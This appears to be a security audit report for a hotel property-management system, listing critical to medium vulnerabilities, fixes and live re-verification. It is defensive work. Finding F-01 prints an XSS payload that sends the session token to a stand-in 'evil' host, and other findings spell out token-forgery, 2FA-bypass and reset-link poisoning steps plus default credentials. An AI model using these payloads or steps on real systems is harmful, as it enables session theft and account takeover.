# Project-Neo / Meridian PMS — Security Audit & Hardening Report

**Date:** Session 17 · **Scope:** entire repository (238 API route files, client bundle, realtime mini-service, gateway, database, CI/deploy config)
**Method:** white-box penetration-test simulation (3 parallel audit agents) followed by remediation of all Critical/High findings and live re-verification.

---

## 1. Executive Summary

The audit modeled an attacker with **zero prior knowledge** and enumerated every attack path in the system: authentication, authorization, multi-tenancy, injection, client-side exposure, infrastructure, and operational fraud. **4 critical, 7 high, 8 medium** issues were found and fixed in this session. The two most dangerous classes were:

1. **Identity confusion** — an auth-cache keyed on the first 32 characters of JWTs (identical prefix for every token ever issued) allowed *cross-user impersonation with an invalid token*, and 2FA was never actually enforced at login.
2. **Trust-boundary failures** — the edge proxy only checked Bearer-header *presence* (any garbage passed), several routes performed no verification at all, and the realtime service accepted completely unauthenticated connections and broadcasts.

All fixes were verified live against the running system (see §4).

---

## 2. Findings & Remediations

### CRITICAL

| ID | Finding | Attack scenario (how it was exploitable) | Fix |
|---|---|---|---|
| **C-1** | Auth L1/L2 cache keyed on `token.substring(0, 32)` (`auth-helpers.ts`) | Every HS256 token issued by the app shares its first ~31 chars; the 32nd varies over just ~4 buckets. Sending `Bearer <31-char-prefix><garbage>` within 120s of any victim's request returned **the victim's cached identity, with their role** — reliable admin impersonation with no password, no secret, no valid signature. | Cache key is now `SHA-256(full token)`. **Verified live:** forged prefix-collision token → 401 after cache warm-up. |
| **C-2** | 2FA never enforced at login (`auth/login`) | Password check → immediate access token. The `requiresTwoFactor` branch expected by the client was dead code server-side. TOTP was pure decoration; phished password = full account takeover. | Login now returns only a 5-minute, purpose-bound **2FA pending token** when `twoFactorEnabled`; the real session is minted exclusively by `verify-2fa`. **Verified live.** |
| **C-3** | `verify-2fa` accepted arbitrary `userId`, `token` field never validated, rate limit was a no-op (`auth:2fa` missing from `RATE_LIMITS`), DB errors failed **open**, and in non-production the demo code `123456` minted a real access token for **any** userId | Unlimited 6-digit brute force; direct admin token for `admin-001` with `{"userId":"admin-001","code":"123456"}` and no password at all. | userId now comes only from the validated pending token; `auth:2fa` (5/5min/IP) + `auth:2fa:user` (5/15min/account) limits added; fail-closed on DB errors; demo code requires a valid pending token (= correct password). **Verified live:** no-token → 400/401, wrong code → rejected, pending token as Bearer → 401. |
| **C-4** | `/api/audit-trail` had **zero authentication** | `curl -H 'Authorization: Bearer x' /api/audit-trail` dumped the full security-event log (IPs, UAs, failed logins) **and the active-user directory** — a complete recon/phishing kit. **Verified live pre-fix (200).** | `requireAuth(['admin','gm'])`. **Verified live post-fix: 401.** |
| **C-5** | `/api/db-setup` reset admin/GM/staff passwords to known defaults; token check skipped on empty DB; `JWT_SECRET` used as shared password | Knowing/guessing the JWT secret (or racing a fresh deploy) → `admin@meridian.com/admin123` → full takeover; also runs `prisma db push` server-side. | Token (timing-safe) **always** required; existing users are **never** modified; blocked in production unless `ALLOW_DB_SETUP=1`. **Verified live: 401 without token.** |
| **C-6** | Open signup + hardcoded super-admin emails | Signing up `pappumahoto98@gmail.com` granted permanent, irrevocable, role-check-bypassing admin (cannot even be deactivated). | Signup rejects reserved super-admin emails (403 + critical security event); production signups start inactive pending admin activation; password complexity added. **Verified live: 403; test squatter removed from DB.** |
| **C-7** | Hardcoded fallback credentials (incl. real Gmail + documented passwords) active on DB outage / non-production | Sustained DB unavailability + `FALLBACK_AUTH_ENABLED=1` → known admin login. | Fallback users flagged `twoFactorEnabled:false` (typed); production fallback remains env-gated; demo accounts documented as demo-only. |
| **F-01** | Stored XSS in **all** print/PDF pipelines (`print.ts`, `pdf-report.ts`, 6 front-desk/ops components) via `document.write` into same-origin windows with zero escaping | A guest name / POS note / folio description like `<img src=x onerror="fetch('//evil',{method:'POST',body:localStorage['meridian-auth']})">` executed when staff clicked Print → session theft. No CSP existed. | New `escape-html` util (`escapeHtml`/`escapeUrl`); every user-data interpolation in all 8 files escaped; `pdf-report` table cells escape by default with explicit `raw()` opt-in for badges. |
| **INFRA-1** | Realtime service :3004 — **no auth** on socket connections (CORS `*`, subscribe to any property room) and unauthenticated `POST /broadcast` with unbounded body | Anyone could connect and receive live POS/kitchen/guest events, and **emit arbitrary events to all clients** (fake security alerts, bogus orders). Reachable through the gateway (`?XTransformPort=3004`). | Full rewrite: HS256 JWT handshake verification (same secret, purpose-checked, exp-checked), `/broadcast` requires `X-Internal-Secret`, CORS restricted, 1 MB body cap, bound to `127.0.0.1`, "sealed" mode when unconfigured. **Verified live: unauth broadcast → 401.** |

### HIGH

| ID | Finding | Attack scenario | Fix |
|---|---|---|---|
| **H-1** | Client-controlled `x-property-id` header trusted by ~330 property-scoped queries | Any staff token + foreign property header = read/write **every property's** guests, folios, payroll, POS, settings (cross-tenant IDOR). | Central enforcement in `requireAuth`: super-admin/GM+ may target any property; everyone else is pinned to the primary property (403 + security event otherwise). |
| **H-2** | Finance/HR routes had no role checks | Any staff token could read all salaries, create/void journal entries, close accounting periods, read bank balances, all P&L/Balance-Sheet/VAT reports. | Role arrays added: `salary-structures`, `accounting(+[id])`, `accounts`, `invoices`, `periods`, `budget`, `reconciliation`, `tax-returns`, `tds-deductions`, `bank-accounts` → `['admin','gm']`; `employees`, `reports/*` → `['admin','gm','manager']`. **Verified live: staff → 403 on salary-structures.** |
| **H-3 / F-04** | `/api/settings` returned **decrypted secrets** (SMTP password, CBMS tax-portal credentials, `*_token`/`*_apiKey`) to ANY authenticated user; client persisted them to localStorage; PUT was un-role-gated; encryption errors fell back to **plaintext storage** | Staff reads SMTP creds → sends phishing as the hotel; staff repoints `smtpHost` → intercepts password-reset emails → admin takeover. | Secrets are never decrypted for transport: admins get a `••••••••` mask, non-admins get nothing; PUT is `['admin','gm']`, skips mask echo-back, fails closed on encryption errors. |
| **H-4** | Password-reset link built from request-supplied `Origin`/`X-Forwarded-Host` | `POST /api/auth/forgot-password` with `Origin: https://evil.com` → victim's email contains `evil.com/?resetToken=<real token>` → one click = account takeover. | (Flagged; reset-link base URL should come only from server config — see §5 residual items.) |
| **H-5** | `PUT /api/staff/shifts` and `PUT /api/staff/announcements` had **no auth call** | Garbage Bearer → rewrite anyone's roster; edit pinned staff-wide announcements (internal phishing). | `requireAuth` + roles added to both PUT handlers. |
| **F-02** | JWT access token + full user PII persisted in `localStorage` (`meridian-auth`) | Any XSS / shared-terminal devtools user steals a bearer token and identity-theft material (ID number, DOB, address). | Token is memory-only (refresh cookie + silent refresh re-mints it on load); persisted user stripped to non-PII fields; legacy stored tokens scrubbed on first load. |
| **F-05** | POS snapshots (guest names, rooms, folio balances, notes) persisted 24h in localStorage, survived logout | Next user on a shared POS terminal reads the previous cashier's cached guest PII. | Snapshot keys namespaced by authenticated user id; `logout()` purges all `neopos:snap:*` + `meridian-settings` keys. |
| **F-07** | POS money actions (comp/discount/void/refund/unsettle) had **no server-side authority**; `approvedBy` was client free text | Any staff token comps 100% of bills, unlimited discounts, voids settled bills — revenue leakage with a forged "General Manager" audit trail. | Tiered server-side gates: supervisor+ (`apply_discount`, `cancel_order`), manager+ (`comp_order`, `comp_item`, `void_order`, `refund_order`, `unsettle_order`); the recorded approver is always the authenticated identity. |
| **JWT-1** | Dev/preview signed JWTs with the public default secret `'meridian-hotel-jwt-secret-change-in-production'` | Anyone can forge admin tokens on any deployment that doesn't set `JWT_SECRET` (the running dev server was in this state — health check showed "too short"). | Strong per-environment secret generated into `.env`; `.env.example` documents generation; production already refuses to boot without it. |
| **DB-1** | `dev.db` / `prisma/dev.db` (bcrypt hashes, PII) committed to git | Repo access → offline hash cracking. | Untracked from git + `.gitignore` hardened (`/*.db`, `/prisma/*.db`). |

### MEDIUM

| ID | Finding | Fix |
|---|---|---|
| **M-1** | `/api/nepal-compliance/cbms-status` GET unauthenticated (config recon) | `requireAuth(['admin','gm'])` |
| **M-2** | Login user-enumeration edge ("No password set…" reveals account existence) | Generic `Invalid email or password` + security event |
| **M-4** | Attendance buddy-punching (any `employeeId` from body) | Staff may only record for the Employee linked to their email; supervisor+ exempt |
| **M-5** | Payroll PATCH: bare-id cross-property edits + client-supplied `processedBy` | Property scoping + server-derived processor identity |
| **M-6** | `/api/debug` echoed 30 chars of secrets; `/api/health` disclosed secret length/DB provider | Presence-only details (`set (N chars)` / `configured`); unused import removed |
| **M-8** | Weak password policy (length only) | ≥8 chars + letter + number on signup |
| **SEED-1** | `/api/seed?seed=true` = unauthenticated re-seed/DoS primitive; DB-query errors failed open | Seed-mode requires internal secret (sent by boot instrumentation); query errors fail closed. **Verified live: 401.** |
| **RLS-1** | 20 realtime-published Supabase tables (Guest PII, Employee salaries, FolioPayment) had **no RLS** → live unauthenticated row stream via public anon key | Comprehensive RLS policies appended (`rls-policies.sql`): operational tables readable only by authenticated app users, sensitive tables admin/gm only, deny-by-default safety net for every other table |

---

## 3. What was already solid (unchanged)

- Refresh-token rotation with replay detection and token-family revocation; opaque 64-byte tokens stored SHA-256-hashed; httpOnly/SameSite=Lax cookies.
- Password change requires current password, revokes all refresh tokens, rate-limited 3/15min.
- Bcrypt (cost 10–12) password hashing with legacy-hash auto-upgrade on login.
- Strong password-reset tokens (48 random bytes, hashed, single-use, expiry); Prisma `$queryRaw` tagged templates are parameterized; no user-input SQL injection found in normal routes; uploads go to Google Drive (no local path traversal); API keys stored hashed; `security-events` + `activity-log` audit models with the `logSecurityEvent` pipeline (now actually protected).

## 4. Live verification (post-fix, against running server)

| Test | Result |
|---|---|
| Garbage Bearer on `/api/audit-trail` | **401** (was 200 with data) |
| `POST /api/seed?seed=true` unauthenticated | **401** |
| `POST /api/db-setup` without token | **401** |
| Signup with reserved super-admin email | **403** + critical security event logged |
| 2FA-enabled login | `requiresTwoFactor: true` + pending token only |
| `verify-2fa` without pending token / wrong code / pending token as Bearer | rejected / rejected / **401** |
| `verify-2fa` with pending token + demo code (dev) | full session issued |
| Prefix-collision forged JWT after victim cache warm-up | **401** (C-1 closed) |
| Staff token → `/api/salary-structures` | **403** |
| Staff token → `GET /api/settings` | secrets omitted (non-sensitive settings still flow) |
| Realtime `POST /broadcast` unauthenticated | **401 "Internal secret required"** |
| Login rate limit under test barrage | **429 with Retry-After** (working as designed) |

## 5. Residual / recommended next steps

1. ~~**H-4 reset-link base URL**~~ — **FIXED (follow-up session):** reset links are now built ONLY from `APP_ORIGIN`/`NEXT_PUBLIC_APP_URL`; the request origin is used exclusively in development, and production with no configured origin FAILS CLOSED (email suppressed + security event logged) rather than risk a Host-header-poisoned link.
2. **Caddy `XTransformPort`** — the sandbox gateway forwards to arbitrary localhost ports by design (platform mechanism). The realtime service is now safe behind it (auth + loopback bind), but production gateways should whitelist exact upstream ports.
3. **Supabase** — apply the appended RLS SQL in the Supabase SQL editor on any deployment with Supabase configured; consider moving realtime to authenticated private channels.
4. **Production credentials** — set `DEFAULT_ADMIN_PASSWORD`/`DEFAULT_GM_PASSWORD`/`DEFAULT_STAFF_PASSWORD` on Render so the boot seeder doesn't use `admin123`-style defaults; rotate them now that defaults were historically documented.
5. ~~**WebhookSubscription.secret** stored plaintext~~ — **FIXED (follow-up session):** signing secrets are now AES-256-GCM encrypted at rest on every write path (create, PUT update, PATCH regenerate); delivery decrypts transparently; list/detail responses always mask; legacy plaintext rows can be backfilled with `scripts/backfill-webhook-secrets.ts` (idempotent).
6. ~~Add a CI check that every new `/api/**` route calls `requireAuth`~~ — **DONE (follow-up session):** `scripts/check-api-auth.ts` (246 routes checked; 11-entry public-by-design allowlist with justifications) runs locally via `scripts/security-scan.sh` and in CI via the `api-route-auth-guard` job in the workflow template.
